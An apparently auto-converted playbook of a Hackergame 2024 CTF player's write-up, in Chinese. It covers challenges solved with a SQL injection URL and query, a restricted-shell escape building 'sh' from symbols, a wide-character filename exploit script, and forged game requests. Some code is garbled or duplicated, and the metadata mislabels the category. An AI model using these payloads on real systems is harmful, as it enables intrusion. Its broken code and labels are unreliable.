# Imported HTML

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FB16389EC6AA28B9`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/benpigchu/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/benpigchu/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

和往年一样，输入速度挑战是否成功写在 URL search param 里了，所以我直接按照要求填入 true 即可。 不过显然也可以写一点 User Script 自动输入吧……

## Concept

和往年一样，输入速度挑战是否成功写在 URL search param 里了，所以我直接按照要求填入 true 即可。 不过显然也可以写一点 User Script 自动输入吧……

## Objective

Reproduce the documented solution for Imported HTML and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 无法获得的秘密
- 无法获得的秘密 (command 2)
- 无法获得的秘密 (command 3)
- 比大小王

## Tools

netcat, python, pwntools, file, git, z3

## Phases

### analysis: 无法获得的秘密

鉴于这个电脑是有 python3 的，所以我们可以写一些脚本进行一些处理。然后这个电脑是有 Firefox 的，所以我们可以生成 HTML 文件直接把数据画在 canvas 上。然而，由于颜色在传输过程中可能出现一些偏差（打开浏览器的开发者工具的网络一栏可以发现它在显示过程中至少有一步是过了一道 jpeg 编码的），所以最终我把每个字节画成两个像素，变成 512x2048 的图片，这样就算传输过程中出现小小的失真，也能恢复出正确的数据。 具体来说，首先我们手动用远程电脑上的 vim 创建这么一个脚本： 运行它之后，我们便可以获得一个 HTML 文件。用远程电脑上的 Firefox 打开之后，便可以看到表示文件内容的图像了。在浏览器的开发者工具里选中绘制屏幕的 canvas 元素，并在控制台运行以下代码，便可以把图片提取出来： 最后在图像编辑软件里拼接好，就可以用以下脚本提取数据： 这么早做这道题也是想要抢首杀。果然抢到了，好耶！

```py
with open("in.txt","rb") as fin:
 with open("out.html","w") as fout:
 data=fin.read()
 fout.write('

html

')
 fout.write(f'

')
```

### analysis: 无法获得的秘密 (command 2)

鉴于这个电脑是有 python3 的，所以我们可以写一些脚本进行一些处理。然后这个电脑是有 Firefox 的，所以我们可以生成 HTML 文件直接把数据画在 canvas 上。然而，由于颜色在传输过程中可能出现一些偏差（打开浏览器的开发者工具的网络一栏可以发现它在显示过程中至少有一步是过了一道 jpeg 编码的），所以最终我把每个字节画成两个像素，变成 512x2048 的图片，这样就算传输过程中出现小小的失真，也能恢复出正确的数据。 具体来说，首先我们手动用远程电脑上的 vim 创建这么一个脚本： 运行它之后，我们便可以获得一个 HTML 文件。用远程电脑上的 Firefox 打开之后，便可以看到表示文件内容的图像了。在浏览器的开发者工具里选中绘制屏幕的 canvas 元素，并在控制台运行以下代码，便可以把图片提取出来： 最后在图像编辑软件里拼接好，就可以用以下脚本提取数据： 这么早做这道题也是想要抢首杀。果然抢到了，好耶！

```js
document.body.append((()=>{a=new Image();a.src=$0.toDataURL();return a})())
```

### analysis: 无法获得的秘密 (command 3)

鉴于这个电脑是有 python3 的，所以我们可以写一些脚本进行一些处理。然后这个电脑是有 Firefox 的，所以我们可以生成 HTML 文件直接把数据画在 canvas 上。然而，由于颜色在传输过程中可能出现一些偏差（打开浏览器的开发者工具的网络一栏可以发现它在显示过程中至少有一步是过了一道 jpeg 编码的），所以最终我把每个字节画成两个像素，变成 512x2048 的图片，这样就算传输过程中出现小小的失真，也能恢复出正确的数据。 具体来说，首先我们手动用远程电脑上的 vim 创建这么一个脚本： 运行它之后，我们便可以获得一个 HTML 文件。用远程电脑上的 Firefox 打开之后，便可以看到表示文件内容的图像了。在浏览器的开发者工具里选中绘制屏幕的 canvas 元素，并在控制台运行以下代码，便可以把图片提取出来： 最后在图像编辑软件里拼接好，就可以用以下脚本提取数据： 这么早做这道题也是想要抢首杀。果然抢到了，好耶！

```py
from PIL import Image

with Image.open("data2.png") as im:
 with open("out.bin","wb") as fout:
 data=list(im.getdata())
 color=im.getpalette() # 我使用的 Paint.NET 是使用色板模式保存的，所以需要再从色板中获取真正的颜色
 result=[]
 for pix in data:
 result.append(round(color[pix*3]/16))
 for i in range(len(result)//2):
 fout.write((result[2*i]*16+result[2*i+1]).to_bytes())
```

### analysis: 比大小王

由于按按钮之后有一个后摇，并且服务端会检查用时，所以直接用脚本模拟点击是肯定过不去的。但是，模拟请求就能通过了。服务器还对提交时间进行了判断，如果太快提交就会被发现开挂，所以需要等待至少开场动画那么长的时间。代码如下：

```js
(async ()=>{
 const gameRespond=await fetch("http://{target_ip}:12122/game", {
 "headers": {
 "accept": "*/*",
 "accept-language": "zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-HK;q=0.6,zh-TW;q=0.5,ja-JP;q=0.4,ja;q=0.3",
 "cache-control": "no-cache",
 "content-type": "application/json",
 "pragma": "no-cache"
 },
 "referrer": "http://{target_ip}:12122/",
 "referrerPolicy": "strict-origin-when-cross-origin",
 "body": "{}",
 "method": "POST",
 "mode": "cors",
 "credentials": "include"
 });//开始！
 const game=await gameRespond.json()
 await new Promise(res=>setTimeout(res,10000))
 await fetch("http://{target_ip}:12122/submit", {
 "headers": {
 "accept": "*/*",
 "accept-language": "zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-HK;q=0.6,zh-TW;q=0.5,ja-JP;q=0.4,ja;q=0.3",
 "cache-control": "no-cache",
 "content-type": "application/json",
 "pragma": "no-cache"
 },
 "referrer": "http://{target_ip}:12122/",
 "referrerPolicy": "strict-origin-when-cross-origin",
 "body": JSON.stringify({
 inputs:game.values.map(([a,b])=>a>b?">":"<")
 }),
 "method": "POST",
 "mode": "cors",
 "credentials": "include"
 });//提交
})()
```

### analysis: PaoluGPT - 千里挑一

直接访问所有页面上的链接就可以找到哪一个含有 flag。以下为自动遍历脚本： 找到之后拉到页面结尾即可获得 flag。

```js
(async ()=>{
 const links=[...document.querySelectorAll("li a")].map(e=>e.href)
 for (const link of links) {
 const respond=await fetch(link)
 const html=await respond.text()
 if(html.includes("flag")){
 console.log(link)
 }
 }
})()
```

### analysis: PaoluGPT - 窥视未知

打开服务端源代码，立即发现可以 sql 注入。那么直接访问以下地址： 这样拼出来的 sql 就是 这样就能找到隐藏的数据条目了。找到之后拉到页面结尾即可获得 flag。

Documented artifact:
https://chal01-mdiohoe9.hack-challenge.lug.ustc.edu.cn:8443/view?conversation_id=%27%20or%20shown%20=%20false--

### analysis: PaoluGPT - 窥视未知 (command 2)

打开服务端源代码，立即发现可以 sql 注入。那么直接访问以下地址： 这样拼出来的 sql 就是 这样就能找到隐藏的数据条目了。找到之后拉到页面结尾即可获得 flag。

Documented artifact:
select title, contents from messages where id = '' or shown = false--'

### analysis: 不宽的宽字符

这样肯定不工作啊，因为你把宽字符串的数据当作窄字符串来使用了。本地随机测试一下就会发现，如果输入 a，那么就会正常打开 a 文件，因为输入变成宽字符串之后加上右面的内容，再当作窄字符串使用的话，开头两个字符就是 a 和 \0，自然就会打开 a 文件。想必小 A 随便找的文件名就是单个字母吧。 这样我们只需要让输入的文件名转为 UTF-16 之后再转为字节时开头是 Z:\theflag 后面跟一个 \0 就好。要做到这一点，我们只需要把每两个字节的数据塞进一个 UTF-16 字符，再把结果转换为 UTF-8 编码就好。代码如下：

```py
import pwn

token=b"

"

conn = pwn.remote('{target_ip}',14202)
conn.send(token)
conn.send(b"\n")

conn.recvuntil(b"it:")
conn.recvuntil(b"\n")
data=b"Z:\\theflag\0!"
filename="".join(chr(data[2*i]+256*data[2*i+1]) for i in range(len(data)//2)) # 二合一编码

conn.send(filename.encode())
conn.interactive()
```

### exploitation: PowerfulShell

先来研究一下还有什么符号可以用，结果是: 那么用这些符号可以做些什么呢？首先我们可以定义任意多的变量，因为可以用 _ 制造变量名，并用 = 定义内容。其次我们可以用 ~ 获得家目录路径，并用 $- 获得 Shell 的选项。而这两个字符串分别是 /Players 和 hB，而取子字符串的语法 ${:1:2} 刚好也可以用，所以我们就可以从这两个字符串里提取出 sh，从而逃逸到真正的 shell 里。具体命令如下： 之后就可以直接使用 cat /flag 获取 flag 了。

Documented artifact:
~`$-_=+[]{}|:
123456789

### exploitation: PowerfulShell (command 2)

先来研究一下还有什么符号可以用，结果是: 那么用这些符号可以做些什么呢？首先我们可以定义任意多的变量，因为可以用 _ 制造变量名，并用 = 定义内容。其次我们可以用 ~ 获得家目录路径，并用 $- 获得 Shell 的选项。而这两个字符串分别是 /Players 和 hB，而取子字符串的语法 ${:1:2} 刚好也可以用，所以我们就可以从这两个字符串里提取出 sh，从而逃逸到真正的 shell 里。具体命令如下： 之后就可以直接使用 cat /flag 获取 flag 了。

```bash
__=~
__=$__$-
${__:7:2}
```

### analysis: 强大的正则表达式 - Easy

众所周知，十进制整数能被 16 整除等效于结尾四位可以被 16 整除，所以我们只需要匹配结尾四位就好。代码如下： 注意我没有处理小于 10000 的情况，不过由于数据范围，这种情况几乎不会发生。

```py
import pwn

token=b"

"

conn = pwn.remote('{target_ip}',30303)
conn.send(token)
conn.send(b"\n")

conn.recvuntil(b"(1~3): ")
conn.send(b"1\n")
conn.recvuntil(b"regex: ")

regex="(0|1|2|3|4|5|6|7|8|9)*("+"|".join(str(i).zfill(4) for i in range(0,10000,16))+")"
conn.send(regex.encode())
conn.send(b"\n")
conn.interactive()
```

### analysis: 强大的正则表达式 - Medium

众所周知，字符串形式的整数对常数求模是可以用有限状态机来实现的。我们让状态代表当前的余数，由于余数可以由去掉最后一位的余数和最后一位唯一确定，所以可以直接得到状态转移规则。有限状态机构建出来之后，直接按照标准的方式一步步擦除状态，就可以把有限状态机转换为对应的正则表达式。代码如下：

```py
import pwn

token=b"

"

conn = pwn.remote('{target_ip}',30303)
conn.send(token)
conn.send(b"\n")

import pwn

token=b"122:MEYCIQCQBLSYP3hXWkDfJqyt1TC9YpQlIz2cTyBQwQCevhNr3wIhAMIVII2AE8pe/M52Hvd5kflNs8CYs1oCr2vSdY3V7wjC"

conn = pwn.remote('{target_ip}',30303)
conn.send(token)
conn.send(b"\n")

conn.recvuntil(b"(1~3): ")
conn.send(b"2\n")
conn.recvuntil(b"regex: ")

n=13
paths=[[[] for _ in range(n)] for _ in range(n)]

# 构建状态转移矩阵
for i in range(n):
 paths[i][(2*i)%n].append("0")
 paths[i][(2*i+1)%n].append("1")

def path_union(list):
 return "("+"|".join(list)+")"

state_count=n
while state_count>1:
 target=state_count-1
 loop=""
 if len(paths[target][target])>0:
 loop=path_union(paths[target][target])+"*"
 # 擦除状态后重写相关的边
 for i in range(target):
 for j in range(target):
 if len(paths[i][target])>0 and len(paths[target][j])>0:
 paths[i][j].append(path_union(paths[i][target])+loop+path_union(paths[target][j]))
 state_count-=1

regex=path_union(paths[0][0])+"*"

conn.send(regex.encode())
conn.send(b"\n")
conn.interactive()
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/benpigchu/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/benpigchu/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
